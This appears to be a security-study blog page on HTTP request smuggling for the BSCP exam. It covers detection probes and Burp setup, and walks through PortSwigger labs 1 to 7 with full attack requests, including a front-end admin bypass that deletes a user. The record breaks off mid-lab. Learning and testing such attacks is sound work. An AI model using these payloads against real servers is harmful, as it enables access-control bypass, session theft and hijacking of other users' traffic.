---
title: "Http Request Smuggling"
date: 2026-12-10
draft: false
description: "Theory, testing methodology, bypass techniques and PortSwigger HTTP-Request-Smuggling lab write-ups for BSCP exam preparation."
tags:
  - Http-request-smuggling
  - web
  - bscp
categories:
  - methodology
---

## Description

HTTP Request Smuggling happens when a **front-end** server (proxy / CDN) and a **back-end** server disagree about where one request ends and the next one begins. Both servers reuse the same keep-alive TCP connection, so an attacker can hide a second ("smuggled") request inside the first one and the back-end processes it as the next user's real request.

The request boundary is decided by two headers:

- `Content-Length` (CL) - body length in **decimal** bytes.
- `Transfer-Encoding: chunked` (TE) - body sent as chunks: `<hex-size>\r\n<data>\r\n ... 0\r\n\r\n`.

If both headers are present and each server trusts a different one, the desync exists:

| Type | Front-end uses | Back-end uses |
| :-- | :-- | :-- |
| CL.TE | Content-Length | Transfer-Encoding |
| TE.CL | Transfer-Encoding | Content-Length |
| TE.TE | TE (obfuscated so one side ignores it) | TE |
| CL.0 | Content-Length | nothing (no length check) |
| H2.CL | HTTP/2 length | CL after HTTP/1.1 downgrade |
| H2.TE | HTTP/2 request carrying TE | TE after downgrade |

HTTP/2 **CRLF injection** (smuggling `\r\n` inside an HTTP/2 header value), HTTP/2 **request splitting** and **response queue poisoning** are the same family - the front-end downgrades HTTP/2 badly.

### Byte counting rules (needed for every payload)

- `\r` = 1 byte, `\n` = 1 byte, so `\r\n` = 2 bytes. Count with "Hide non-printable characters" OFF.
- Chunk terminator `0\r\n\r\n` = 5 bytes.
- Chunk sizes are **hex**, `Content-Length` is **decimal**.
- Select the smuggled text in Burp Inspector to read its hex length (92 = `5c`, 94 = `5e`, 112 = `70`, 129 = `81`).
- **The +1 rule (CL.TE):** a prefix delivered after a 0-chunk needs CL = prefix bytes + 1, so the back-end reads slightly past the prefix and the next request starts on a fresh line.
- **TE.CL:** the outer CL covers the whole smuggled request *including* the terminating `0\r\n`; the hex chunk size covers the request *excluding* it.
- **Count what the back-end sees** - re-derive every length from the back-end's viewpoint, not the front-end's.
- **Capture rule:** request stored but cookie incomplete -> grow the CL; timeout -> the claimed length exceeds what the victim sends, shrink it.

## Impact

| Impact | Mechanism | Site feature that hints at it |
| :-- | :-- | :-- |
| Bypass front-end security controls | Smuggle the request (e.g. `GET /admin`, `Host: localhost`) so the path filter never sees it | `/admin` returns 403 / "blocked" before the app answers |
| Reveal front-end request rewriting | Smuggle a POST with an oversized CL that swallows the next request; the reflection shows every header the front-end added | A search box that reflects the search term |
| Capture other users' requests | Smuggle a request to a storing endpoint with a large CL so the victim's next request lands in the stored body, cookies included | Comment form that stores and displays text |
| Deliver reflected XSS | Put the XSS in a reflected field of the smuggled request so it fires in the victim's response | Any input echoed in the response (`User-Agent` on the post page) |
| Response queue poisoning | Desync responses: the back-end emits two responses for one front-end request, the queue shifts, the next browser gets someone else's response | Victim / admin logs in on an interval |
| Cache / stored XSS at scale | Poison a cache key or store persistent XSS through a smuggled request | Static resources with caching, `/resources/js`-style dirs |

## How to Identify (exam)

### Recon hints - when to suspect smuggling at all

A desync needs two servers in a chain (reverse proxy / load balancer / CDN). Clues: `Server`, `Via`, `X-Cache`, `X-Served-By` response headers; `/admin` answering 403 at the front-end before anything is forwarded; the browser talking **HTTP/2** in Burp (there is an HTTP/1.1 downgrade behind it); a POST endpoint with a controllable body (search, login, comments, upload); a front-end that rewrites requests or adds headers; reflecting features (search, echoed User-Agent).

**Exam shortcut:** two servers in a chain + a POST-able body + any of {HTTP/2, path blocked at the front-end, front-end-added headers, static assets from the same back-end} = probe for smuggling. Two clues together = near-certain.

### Phase 1 - Quick smoke (1 minute)

- Request **hangs / times out** -> front-end uses CL (it dropped the bytes the back-end waits for).
- `Invalid request` / `400` -> front-end uses TE (it parsed chunks and found garbage).
- Shortcut: **hangs = CL, Invalid = TE**.
- Run the **HTTP Request Smuggler** extension (right-click -> Smuggle Probe on `/`) as a hint only - it covers HTTP/1.1, misses the H2 family, and can false-positive. Always confirm manually.

### Phase 2 - Classic probes over HTTP/1.1 (with the repeater prep applied)

Send each probe and read only the response signature (all use CL:6 + `Transfer-Encoding: chunked`):

| Probe | Payload body | Response | Verdict |
| :-- | :-- | :-- | :-- |
| A1 | `3\r\nabc\r\nX` | hangs / timeout (back-end waits for chunk bytes) | CL.TE |
| A2 | `1\r\nabc\r\nX` | instant `Invalid request` (front-end rejects the broken chunk) | TE.CL (front-end side) |
| A3 | `0\r\n\r\nX` | 200 + trailing X dropped = front-end TE; if it hangs, the back-end waits for byte 6 | TE.TE / TE.CL (back-end confirmation) |
| A4 | `0\r\n\r\nX` with a 2nd obfuscated TE (`Transfer-Encoding: x`) | hangs = back-end TE bypassed | TE.TE (confirmed) |

![Detection protocol part 1 - suspicion, repeater prep and probe signatures](/images/HTTP-Req-Smuggling/fig1_detection_part1.png)

### Phase 3 - Payload-to-verdict matrix (learn this table)

| Probe result | Class | Exploit template |
| :-- | :-- | :-- |
| A1 hangs | CL.TE | GPOST prefix (Lab 1) |
| A2 invalid + A3 hangs | TE.CL | outer CL:4 + hex chunk (Lab 2) |
| A3 200 + A4 hangs | TE.TE | double TE, second obfuscated (Lab 3) |
| All classic probes clean + the site speaks HTTP/2 | **not "no vuln"** - go to Phase 4 | H2 family |
| H2 probe pair -> follow-up GET / returns 404 for YOUR path | H2.CL | exploit-server redirect (Lab 11) |
| CRLF header probe -> 404 for YOUR path | H2.TE via CRLF / request splitting | session capture (Labs 12, 14) |
| POST to a static file with inflated CL -> hangs | CL.0 | tab-group single connection (Lab 15) |
| Repeated malformed prefix -> your connection receives someone else's 302/admin | Response queue poisoning (H2.TE) | Intruder loop (Lab 13) |

![Detection protocol part 2 - verdict matrix and the HTTP/2 probes](/images/HTTP-Req-Smuggling/fig2_detection_part2.png)

**Why you can be sure:** each verdict is a unique observable produced by a unique mechanism, and no other vulnerability class produces a **cross-request effect** - an innocent `GET /` answering with content derived from bytes you placed in a previous POST.

### Phase 4 - HTTP/2 probes (what the scanner never reports)

Send attack + normal request **on one connection** (tab group -> send sequence, single connection):

1. **H2.CL**: keep `POST / HTTP/2`, body `x=1` + raw second request with an embedded `Content-Length: 0` and a non-existent path -> a 404 for YOUR path on the follow-up proves it.
2. **H2.TE via CRLF**: Inspector -> Request headers -> add a header `foo` with value `bar\r\nTransfer-Encoding: chunked`, body `0\r\n\r\n` + smuggled request -> 404 for YOUR path on the follow-up.
3. **Request splitting**: header value containing `\r\n\r\nGET /nope HTTP/1.1` -> repeat until your connection gets another user's 302.
4. **CL.0**: POST to a static file (e.g. `/resources/images/x.svg`) with an inflated `Content-Length` -> a hang means the back-end never reads that body.
5. **Queue poisoning**: send the malformed prefix repeatedly -> YOUR connection receives someone else's 302 + session.

HTTP/2 details: keep the request in native HTTP/2 (no downgrade), and type CRLF values in the Inspector header-value field so Burp keeps them as literal bytes.

### Where the scanner still helps

Smuggle Probe once per target, and for the response-queue lab point it at an **HTTP/2** request - that is the only case where it reports anything, and even then it cannot name the class. Everything else is manual.

### Function inventory - which app features carry smuggling

| Vector | Transport precondition | Application surface to look for |
| :-- | :-- | :-- |
| CL.TE / TE.CL / TE.TE basics | HTTP/1.1 chain | Any POST endpoint with a body; `/` is enough |
| Differential confirmation | same | Any resource whose response differs by path (200 vs 404) |
| Front-end control bypass | front-end blocks `/admin` (403) | Admin panel visible in the site map but blocked |
| Front-end rewriting disclosure | front-end adds/rewrites headers | A search box that reflects the search term |
| Victim request capture | smuggling + a storing endpoint | Comment form that stores and displays text |
| Reflected XSS delivery | smuggling + reflected input | `User-Agent` or any header echoed in a victim page |
| H2.CL / redirect + stored JS | HTTP/2 site, back-end 1.1 | Static dirs like `/resources/js` that 302-redirect by Host |
| H2.TE CRLF + session theft | HTTP/2, back-end accepts smuggled TE | "Recent searches" bound to the session cookie |
| Queue poisoning / H2 split | HTTP/2, victim on a timer | Login flow with a 302; admin logs in every 10-15 s |
| CL.0 | static files on the same chain | `/resources/images/*.svg` reachable via POST |

### Exam route (time-boxed)

| Phase | Action | Box |
| :-- | :-- | :-- |
| 0 | Recon - `Server`/`Via`/`X-Cache`, HTTP/2?, blocked paths, feature inventory | 5 min |
| 1 | Smuggle Probe on `/` (and once as HTTP/2) - hint only | 3 min |
| 2 | Probes A1-A4 over HTTP/1.1 | 5 min |
| 3 | On an HTTP/2 site with clean A1-A4, switch to native HTTP/2 probes | 10 min |
| 4 | Exploit; Intruder automation for victim-timed goals | 15-25 min |

Decision rule: after clean classic probes on an HTTP/2 site, do **not** re-run them with new lengths - switch to HTTP/2 and Phase 4.

### Under pressure - the documented mistakes

- **Update Content-Length left ON** - every probe returns clean 200. Untick it per tab.
- **Counting with non-printable characters hidden** - off-by-one CL values. Turn the toggle ON.
- **Sending attack + normal on separate connections** - no cross-request effect ever appears. Use tab group single connection (and HTTP/1 connection reuse).
- **Concluding "no smuggling" after clean classic probes** - the H2 vectors are invisible to them.
- **Guessing the front-end's added header** - `/admin` stays 403; read the real `X-<random>-Ip` header from the reflection.
- **Manual re-sends against a timer-based victim** - use Intruder: null payloads, 1 concurrent request, 300-800 ms delay.

## HTTP Request Smuggler Extension Usage

- Install from the BApp Store: **HTTP Request Smuggler**.
- Right-click any request -> **Extensions -> HTTP Request Smuggler -> Smuggle Probe**; results show in the extension's tab.
- It tests many obfuscation variants and reports types like `CL.TE`, `TE.CL`, `TE.TE`, `H2.CL`, `H2.TE`, `multiCase`, `dualchunk`, `delayed response`.
- `multiCase` / `dualchunk` -> obfuscation or duplicate TE headers are needed (Lab 3).
- `delayed response` -> timing-based desync (TE.CL family).
- It misses some HTTP/2 cases - fall back to the manual tricks above.
- Always re-verify by hand in Repeater before exploiting.

## Burp Repeater Setup (required before every lab)

Do these 4 steps on **every** request used for smuggling:

1. Downgrade the request to HTTP/1.1 - Inspector -> Request Attributes (skip for HTTP/2 labs).
2. Change the method GET -> POST (right-click -> Change request method).
3. Repeater settings (gear icon) -> uncheck **Update Content-Length**.
4. Delete every unnecessary header between `Host` and `Content-Type`.

Also useful:

- Turn on the **Hide non-printable characters** button so `\r\n` and trailing spaces are visible.
- Keep only `Host`, `Content-Type`, `Content-Length`, `Transfer-Encoding`.
- TE obfuscation values to try: `Transfer-Encoding: xchunked`, `Transfer-Encoding : chunked`, `Transfer-Encoding:[tab]chunked`, ` Transfer-Encoding: chunked`, and duplicate `Transfer-Encoding: chunked` + `Transfer-Encoding: foo=bar`.
- For CL.0 add `Connection: Keep-Alive`, enable **HTTP/1 connection reuse** in the gear menu, group both tabs and use "Send group in sequence (single connection)".
- For HTTP/2 labs enable **Allow HTTP/2 ALPN override** in the Repeater menu.

## BSCP Exam Tips

- Run Smuggle Probe on the root request first, then confirm with the hangs / Invalid test.
- A `Path /admin is blocked` answer from the front-end is the hint to smuggle instead of requesting directly.
- Admin panels in these labs only answer to `Host: localhost` or a reflected `X-<random>-IP` header - find that header from a reflected request first.
- Chunk sizes are hex; count `\r\n` as 2 bytes; include the trailing `\r\n\r\n` after the final `0`.
- Capturing victim requests: start from the official `Content-Length`, increase it byte by byte until the whole cookie appears; on timeout reduce it.
- If the back-end ignores chunked encoding, keep `Update Content-Length` unchecked so your manual value survives.
- Check for a reflected `User-Agent` - it chains into a smuggled XSS.
- H2 labs mostly need Intruder automation (null payloads, 1 concurrent, delay) - do not click forever by hand.

## PortSwigger Labs

### Lab 1 : HTTP request smuggling, basic CL.TE vulnerability

**Goal :** To solve the lab, smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST.

**Analysis :**

Send the `/` root request through the HTTP Request Smuggler extension (`Smuggle Probe`) - it reports a CL.TE desync.

![Lab 1 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab1Smuggle.PNG)

![Lab 1 - Smuggle Probe result 2](/images/HTTP-Req-Smuggling/lab1Smuggle2.PNG)

To confirm manually, prepare the `/` request in Repeater with the 4 steps above and send this probe:

1) Downgrade the HTTP request to 1.1 from the Inspector -> Request Attributes

![Lab 1 - downgrade to HTTP/1.1](/images/HTTP-Req-Smuggling/Lab1Smuggle3.PNG)

2) Change the request method GET -> POST (right-click -> Change request method)

![Lab 1 - change request method](/images/HTTP-Req-Smuggling/Lab1Smuggle4.PNG)

3) In Repeater Settings for this tab (gear icon) -> uncheck **Update Content Length**

![Lab 1 - repeater settings](/images/HTTP-Req-Smuggling/Lab1Smuggle5.PNG)

4) Delete all unnecessary headers between `Host` and `Content-Type`

Original request:

```http
POST / HTTP/2
Host: 0ad900480311848183bf1eca00570058.web-security-academy.net
Cookie: session=KHR6vhcJx1CmrN3CcRBpxGlbIqJBEluQ
Sec-Ch-Ua: "Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/xl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

Simplified request:

```http
POST / HTTP/2
Host: 0ad900480311848183bf1eca00570058.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

Then add the header `Transfer-Encoding: chunked`.

Also note: always turn on the **Hide non-printable characters** button.

![Lab 1 - hide non-printable characters](/images/HTTP-Req-Smuggling/Lab1Smuggle6.PNG)

After everything, send the request below (with non-printable characters on, you can see that every space and every line break is 1 length each: `\r` = 1, `\n` = 1):

```http
POST / HTTP/1.1
Host: 0ad900480311848183bf1eca00570058.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

3
abc
X
```

This hangs / times out because the front-end only forwards `Content-Length: 6` bytes (`3\r\nabc`) and drops the `X`, while the back-end uses `Transfer-Encoding: chunked` and keeps waiting for the end of the chunked stream. Front-end = CL, back-end = TE, so the vuln is **CL.TE**.

**Exploitation :**

For exploitation, separate the two requests (both are the `/` root request):

Attack request (must meet the 4 steps above):

```http
POST / HTTP/1.1
Host: 0ad900480311848183bf1eca00570058.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

When sending this in Repeater, make sure it looks like the image below.

![Lab 1 - attack request](/images/HTTP-Req-Smuggling/Lab1Smuggle7.PNG)

What it does: the front-end (CL = 6) forwards `0\r\n\r\nG` as the body, the back-end (TE) reads `0\r\n\r\n` as the chunked terminator, so the leftover `G` stays in the connection buffer and becomes the first byte of the next request.

Normal request (must meet the 4 steps above):

```http
POST / HTTP/1.1
Host: 0ad900480311848183bf1eca00570058.web-security-academy.net
Priority: u=0, i
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

The leftover `G` is prepended to this request line, so the back-end sees `GPOST` - the poisoned method:

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 27

"Unrecognized method GPOST"
```

![Lab 1 - GPOST result](/images/HTTP-Req-Smuggling/lab1Smuggle8.PNG)

And the lab is solved.

------------------------------

### Lab 2 : HTTP request smuggling, basic TE.CL vulnerability

**Goal :** To solve the lab, smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST.

**Analysis :**

As in the previous lab, use the HTTP Request Smuggler extension (`Smuggle Probe`) - the result is TE.CL:

- Front-end -> Transfer-Encoding
- Back-end -> Content-Length

Confirm it manually (the 4 repeater steps from the setup section must be met first):

1) Downgrade the HTTP request to 1.1 from the Inspector -> Request Attributes

![Lab 1 - downgrade to HTTP/1.1](/images/HTTP-Req-Smuggling/Lab1Smuggle3.PNG)

2) Change the request method GET -> POST (right-click -> Change request method)

![Lab 1 - change request method](/images/HTTP-Req-Smuggling/Lab1Smuggle4.PNG)

3) In Repeater Settings for this tab (gear icon) -> uncheck **Update Content Length**

![Lab 1 - repeater settings](/images/HTTP-Req-Smuggling/Lab1Smuggle5.PNG)

4) Delete all unnecessary headers between `Host` and `Content-Type`

Note: always turn on the **Hide non-printable characters** button.

![Lab 1 - hide non-printable characters](/images/HTTP-Req-Smuggling/Lab1Smuggle6.PNG)

Probe 1:

```http
POST / HTTP/1.1
Host: 0ae0009704b989a181e7cf2d00470018.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

1
abc
X
```

![Lab 2 - probe 1](/images/HTTP-Req-Smuggling/Lab2Smuggle2.PNG)

We get `Invalid request` because the front-end uses `Transfer-Encoding: chunked` and treats the `X\r\n` part as an invalid chunk. (`\r\n` is considered the end of a chunk.) So the front-end uses TE.

Probe 2 - now confirm the back-end:

```http
POST / HTTP/1.1
Host: 0ae0009704b989a181e7cf2d00470018.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

![Lab 2 - probe 2](/images/HTTP-Req-Smuggling/Lab2Smuggle3.PNG)

Sending this times out: the front-end uses TE, sees the `0\r\n` terminator and finishes the request, so what really reaches the back-end is only:

```text
0\r\n
\r\n
```

which is 5 characters. The back-end uses `Content-Length: 6`, waits for one more byte and times out. So the back-end uses CL - both servers are identified: **TE.CL**.

**Exploitation :**

Attack request (must meet the 4 steps):

```http
POST / HTTP/1.1
Host: 0ae0009704b989a181e7cf2d00470018.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3
Transfer-Encoding: chunked

1
G
0
```

![Lab 2 - attack request](/images/HTTP-Req-Smuggling/Lab2Smuggle4.PNG)

Normal request (must meet the 4 steps):

```http
POST / HTTP/1.1
Host: 0ae0009704b989a181e7cf2d00470018.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

foo=bar
```

![Lab 2 - normal request](/images/HTTP-Req-Smuggling/Lab2Smuggle5.PNG)

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 28

"Unrecognized method G0POST"
```

The response is poisoned with the `G0` characters because when the attack request is sent:

- **Front-end** uses TE -> finds the `0\r\n` place, so the whole request is forwarded.
- **Back-end** uses CL -> it only reads our `Content-Length: 3` bytes and leaves the two characters `G` and `0` behind (`1\r\n` = 3 characters).

After the attack request finishes, the normal request is prepended with those leftovers, so we get `"Unrecognized method G0POST"`.

Attack request for the lab solution (must meet the 4 steps):

```http
POST / HTTP/1.1
Host: 0ae0009704b989a181e7cf2d00470018.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

56
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 6

0
```

![Lab 2 - final attack request](/images/HTTP-Req-Smuggling/lab2Smuggle6.PNG)

In this attack request we smuggle the whole request below:

```http
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
```

The front-end uses TE, so `0\r\n\r\n` closes the request. The chunk content `0\r\n\r\n` is 5 characters, but as always +1 is needed, so the outer `Content-Length` is 6. The whole smuggled request (without counting `0\r\n\r\n`) is 86 bytes = hex `56`, which is why the chunk size is `56`.

Normal request (must meet the 4 steps):

```http
POST / HTTP/1.1
Host: 0ae0009704b989a181e7cf2d00470018.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

foo=bar
```

![Lab 2 - final normal request](/images/HTTP-Req-Smuggling/Lab2Smuggle7.PNG)

And we solved the lab.

**Note: the community solution is recommended for watching** - https://www.youtube.com/playlist?list=PLGb2cDlBWRUX1_7RAIjRkZDYgAB3VbUSw

------------------------------

### Lab 3 : HTTP request smuggling, obfuscating the TE header

**Goal :** To solve the lab, smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST.

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension, then analyze manually (the 4 repeater steps must be met first).

Send this request:

```http
POST / HTTP/1.1
Host: 0ac9008204bd8667808899dd00ca003b.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

1
abc
X
```

![Lab 3 - probe 1](/images/HTTP-Req-Smuggling/Lab3Smuggle1.png)

We get `{"error":"Invalid request"}`, which means the front-end uses `Transfer-Encoding`.

```http
POST / HTTP/1.1
Host: 0ac9008204bd8667808899dd00ca003b.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

![Lab 3 - probe 2](/images/HTTP-Req-Smuggling/Lab3Smuggle2.png)

This one gets 200, because the front-end uses TE and drops the `X`. If the back-end also used CL, it should have timed out (only 5 characters are forwarded), but it returns 200 - so the back-end also uses TE:

- Front-end -> TE
- Back-end -> TE

Because of that, we add a second (obfuscated) TE header so the two servers handle it differently:

```http
POST /academyLabHeader HTTP/1.1
Host: 0adb002404b67ab883ff7920005100f4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
Transfer-Encoding: foo=bar

0

X
```

The server connection times out, which means the back-end's TE has been bypassed. The `Content-Length` is 6, but the front-end uses TE and drops the `X`, so only 5 characters reach the back-end (`0\r\n\r\n` = 5), and the back-end waits for one more byte and times out.

**Solution :**

Payload we test before attacking - attack request:

```http
POST / HTTP/1.1
Host: 0adb002404b67ab883ff7920005100f4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3
Transfer-Encoding: chunked
Transfer-Encoding: foo=bar

1
G
0
```

We get 200; the back-end only reads `Content-Length: 3` bytes, so it leaves the `G` and `0` behind (`1\r\n` = 3 characters).

![Lab 3 - test attack request](/images/HTTP-Req-Smuggling/Lab3Smuggle3.png)

Normal request:

```http
POST / HTTP/1.1
Host: 0adb002404b67ab883ff7920005100f4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

![Lab 3 - test normal request](/images/HTTP-Req-Smuggling/Lab3Smuggle4.png)

Lab solution payload - attack request:

```http
POST / HTTP/1.1
Host: 0adb002404b67ab883ff7920005100f4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: foo=bar

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

x=1
0
```

How we count:

```http
x=1\r\n
0\r\n
\r\n
```

equals 10, so with the usual +1 it becomes `Content-Length: 11` (the official solution uses 15, but the minimum is 11).

```http
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

x=1
```

The smuggled request is 92 bytes, which is why the chunk size is hex `5c` (the Inspector selection shows `05c`).

![Lab 3 - chunk size in Inspector](/images/HTTP-Req-Smuggling/Lab3Smuggle5.png)

Normal request:

```http
POST / HTTP/1.1
Host: 0adb002404b67ab883ff7920005100f4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

![Lab 3 - final normal request](/images/HTTP-Req-Smuggling/Lab3Smuggle6.png)

And the lab is solved.

------------------------------

### Lab 4 : HTTP request smuggling, confirming a CL.TE vulnerability via differential responses

**Goal :** To solve the lab, smuggle a request to the back-end server, so that a subsequent request for `/` (the web root) triggers a 404 Not Found response.

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension.

![Lab 4 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab4Smuggle1.png)

**Note: manual identification video - https://youtu.be/WB_E6EybP_o?si=FTGWVrQ4iz-M4i-y**

```http
POST / HTTP/1.1
Host: 0a2f006e036e866582ae1ab0005700f6.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

This drops the `X` and hangs, which is the signature of CL.TE (shortcut: hangs = CL, Invalid = TE).

**Exploitation :**

Attack request:

```http
POST / HTTP/1.1
Host: 0a77007f03ff86f682cd291f00d1004f.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

![Lab 4 - attack request](/images/HTTP-Req-Smuggling/Lab4Smuggle2.png)

What this does: the front-end (CL = 35) forwards the whole body, the back-end (TE) reads `0\r\n\r\n` as the chunked terminator and treats the following `GET /404 HTTP/1.1...` as the next request on the connection. That 404 response is then returned to the next real user, which confirms the CL.TE desync.

Normal request:

```http
POST / HTTP/1.1
Host: 0a77007f03ff86f682cd291f00d1004f.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

![Lab 4 - normal request](/images/HTTP-Req-Smuggling/Lab4Smuggle3.png)

And the lab is solved.

------------------------------

### Lab 5 : HTTP request smuggling, confirming a TE.CL vulnerability via differential responses

**Goal :** To solve the lab, smuggle a request to the back-end server, so that a subsequent request for `/` (the web root) triggers a 404 Not Found response.

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension - it shows TE.CL (delayed response).

![Lab 5 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab5Smuggle1.png)

**Exploitation :**

Attack request:

```http
POST / HTTP/1.1
Host: 0a3a008703416f2a81e93475004a00c1.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

x=1
0
```

![Lab 5 - attack request](/images/HTTP-Req-Smuggling/Lab5Smuggle2.png)

What this does: the front-end (TE) accepts the chunk `5e` (94 bytes) and the terminating `0`, so the whole request is forwarded; the back-end (CL = 4) only consumes 4 bytes and treats the rest of the socket data - including `POST /404 HTTP/1.1` - as the next request, which answers 404 to the next real user.

Normal request:

```http
POST / HTTP/1.1
Host: 0a3a008703416f2a81e93475004a00c1.web-security-academy.net
Cookie: session=EbNljHgxI07ZLbk2neralX13U9tj95lx2
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

![Lab 5 - normal request](/images/HTTP-Req-Smuggling/Lab5Smuggle3.png)

------------------------------

### Lab 6 : Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability

**Goal :** To solve the lab, smuggle a request to the back-end server that accesses the admin panel and deletes the user carlos.

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension - it confirms CL.TE.

![Lab 6 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab6Smuggle1.png)

So we smuggle a request for the `/admin` path:

```http
POST / HTTP/1.1
Host: 0a08006203ce0ed0828f9ca20092008a.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

![Lab 6 - /admin smuggle test](/images/HTTP-Req-Smuggling/Lab6Smuggle2.png)

**Note: the admin panel can only be accessed from localhost, so `Host: localhost` is required.**

**Note: the official solution uses `Content-Length: 10`, which is used here as well; only `\r\nx=` (4 characters) exist in the inner body, the remaining bytes are read from the next request on the connection.**

**Exploitation :**

Attack request:

```http
POST / HTTP/1.1
Host: 0a08006203ce0ed0828f9ca20092008a.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 146
Transfer-Encoding: chunked

3
abc
0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 4

x=
```

What this does: the front-end (CL = 146) forwards the full body; the back-end (TE) reads the chunk `3` + `abc`, then `0\r\n\r\n` ends the chunked stream, so `GET /admin/delete?username=carlos...` is executed as the next request - from localhost, which the front-end filter would have blocked.

Normal request:

```http
POST / HTTP/2
Host: 0a08006203ce0ed0828f9ca20092008a.web-security-academy.net
Te: trailers
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

![Lab 6 - normal request](/images/HTTP-Req-Smuggling/Lab6Smuggle3.png)

------------------------------

### Lab 7 : Exploiting HTTP request smuggling to bypass front-end security controls, TE.CL vulnerability

**Goal :** To solve the lab, smuggle a request to the back-end server that accesses the admin panel and deletes the user carlos.

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension - this one is TE.CL, so we smuggle a request to gain access to `/admin`.

![Lab 7 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab7Smuggle1.png)

```http
POST / HTTP/1.1
Host: 0a7700a5049e160380be763b00d200a9.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

70
GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

x=1
0
```

![Lab 7 - /admin smuggle test](/images/HTTP-Req-Smuggling/Lab7Smuggle2.png)

**Note: the official solution uses `Content-Length: 15`, but the minimum is 13; the official chunk size is 71 but 70 also works here.**

What it does: the front-end (TE) accepts the chunk `70` (112 bytes) and the terminating `0`, the back-end (CL = 4) only reads 4 bytes and treats `GET /admin HTTP/1.1...` as the next request, so we can see the admin page. The chunk size is counted in hex over the smuggled request text, counting each `\r\n` as 2 bytes and excluding the final `0\r\n\r\n` - select the text in the Inspector to read the hex value.

**Exploitation :**

Attack request:

```http
POST / HTTP/1.1
Host: 0a7700a5049e160380be763b00d200a9.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

81
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

0
```

